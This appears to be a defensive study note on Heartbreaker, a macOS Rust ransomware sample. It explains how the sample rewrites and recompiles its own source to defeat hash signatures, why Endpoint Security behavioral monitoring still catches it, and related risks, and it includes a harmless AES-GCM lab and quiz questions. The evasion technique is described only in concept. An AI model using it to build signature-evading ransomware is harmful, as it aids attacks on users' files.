> *  **Practical Impact & Operational Risk:** Despite the fancy self-recompilation tricks, Heartbreaker is a low-severity threat. Restricting its scope strictly to `~/Downloads`, ignoring macOS Transparency, Consent, and Control (TCC) limitations, and shipping with a hardcoded global recovery key means it breaks easily. The "Decrypt Files" button is also entirely non-functional.
> *  **Source-Level Metamorphism vs. Binary Rewriting:** Instead of traditional binary packing, polymorphism, or mutating compiled assembly instructions in-memory (which is complex on [Mach-O Binary Format](https://developer.apple.com/library/archive/documentation/Performance/Conceptual/CodeFootprint/Articles/MachOOverview.html) due to code-signing requirements), Heartbreaker treats its own Rust source code as a mutable payload. It tweaks the source, calls out to the compiler toolchain, and swaps out the binary executable on disk for the newly compiled generation. 
> *  **Why Static Signatures Fail Here:** Because every generation modifies its source code before compiling, the resulting compiled binary changes entirely. Its cryptographic hashes and byte-level signatures shift completely, making simple indicators of compromise (IOCs) useless for catching subsequent generations of the same sample.
> *  **The Inherent Limit of Metamorphism:** Even though the malware can shuffle code, inject junk functions, and change its hash via source mutation, it cannot escape the physics of its core objective. To successfully ransom a machine, it *must* interact with the filesystem (e.g., reading and bulk-overwriting user files). 
> *  **Behavioral Detection Advantage:** Because those core file-access actions are unavoidable, static file hashes don't matter to modern behavioral tools. This is precisely where kernel-level monitoring via the [Endpoint Security Framework](https://developer.apple.com/documentation/endpointsecurity) shines—catching the unauthorized bulk modification of user data regardless of how many times the binary mutated its source code or changed its hash during compilation.

---

## 2. Primitive Transfer Bridge
- **macOS:** A malware sample dropping a property list into `~/Library/LaunchAgents/` mirrors persistence techniques seen across native macOS adware and stealers.
- **AWS / IAM / Cloud:** Hard-coding encryption keys or configuration strings inside deployable artifacts parallels embedding sensitive static credentials directly into container images or Lambda deployment packages.
- **SaaS / Enterprise Apps:** Relying purely on static file hashes or simple signature matching to block malicious uploads or scripts fails when payloads utilize polymorphism or source-level rewriting.

## 3. Safe Personal-Mac Lab (5–10 Min)
```bash
python3 -m venv /tmp/lab_venv
/tmp/lab_venv/bin/pip install -q cryptography
cat << 'EOF' > /tmp/lab_demo.py
import os
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

key = AESGCM.generate_key(bit_length=128)
aesgcm = AESGCM(key)
nonce = os.urandom(12)
plaintext = b"critical_tenant_config_data"

ciphertext = aesgcm.encrypt(nonce, plaintext, None)
print(f"Encrypted payload length: {len(ciphertext)}")

decrypted = aesgcm.decrypt(nonce, ciphertext, None)
assert decrypted == plaintext
print("Round-trip decryption verified successfully.")
EOF
/tmp/lab_venv/bin/python /tmp/lab_demo.py
rm -rf /tmp/lab_demo.py /tmp/lab_venv
```

## 4. Blind Recall Check
* **60-Second Look Back:**
1. Why does the inclusion of an authenticated encryption tag (such as in AES-GCM) prevent a file decryptor from silently outputting garbage data when supplied with an incorrect recovery key? <details><summary>Reveal Answer</summary>The GCM authentication tag mathematically binds the ciphertext and key; if an incorrect key is used, decryption fails validation and raises an error instead of returning corrupt plaintext.</details>
  2. How does a malware sample utilizing source-level metamorphism alter its static file hashes while keeping its operational outcome identical? <details><summary>Reveal Answer</summary>By modifying variable names, shuffling functions, or injecting junk code directly into its embedded source templates prior to invoking the local compiler toolchain, changing every byte of the resulting compiled binary.</details>
* **Today's 2 Questions:**
  1. Why does embedding source files via `include_str!` and recompiling locally allow a binary to alter its static hash without changing its runtime behavior? <details><summary>Reveal Answer</summary>Because the final machine code instructions compiled from the mutated source template execute identical logic (such as opening and encrypting files), even though the binary's byte sequence and cryptographic hash change.</details>
  2. How do behavior-based runtime monitors successfully intercept malware like Heartbreaker despite its use of metamorphic recompilation? <details><summary>Reveal Answer</summary>Behavioral engines focus on high-entropy file modifications and rapid write patterns against user directories rather than static binary file hashes, making the underlying mutation irrelevant to detection.</details>

---
## 5. Verified Sources & Further Reading
- **Endpoint Security Framework** — [https://developer.apple.com/documentation/endpointsecurity.md](https://developer.apple.com/documentation/endpointsecurity)
- **Mach-O Binary Format** — [Overview of the Mach-O Executable Format](https://developer.apple.com/library/archive/documentation/Performance/Conceptual/CodeFootprint/Articles/MachOOverview.html)
- **AES-GCM** — [aes_gcm - Rust](https://docs.rs/aes-gcm/0.10.3/aarch64-apple-darwin/aes_gcm)
- **include_str macro** — [include_str in std - Rust](https://doc.rust-lang.org/std/macro.include_str.html)
